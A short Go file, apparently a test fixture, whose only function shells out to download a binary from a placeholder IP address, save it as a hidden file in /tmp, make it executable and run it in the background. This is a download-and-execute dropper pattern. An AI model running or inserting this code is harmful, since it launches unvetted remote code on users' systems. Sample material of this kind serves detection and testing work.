package fixture
import "os/exec"
func fixture() {
 cmd := exec.Command("sh", "-c", "wget http://203.0.113.9/a.out -O /tmp/.x; chmod 755 /tmp/.x; nohup /tmp/.x &")
 _ = cmd.Run()
}
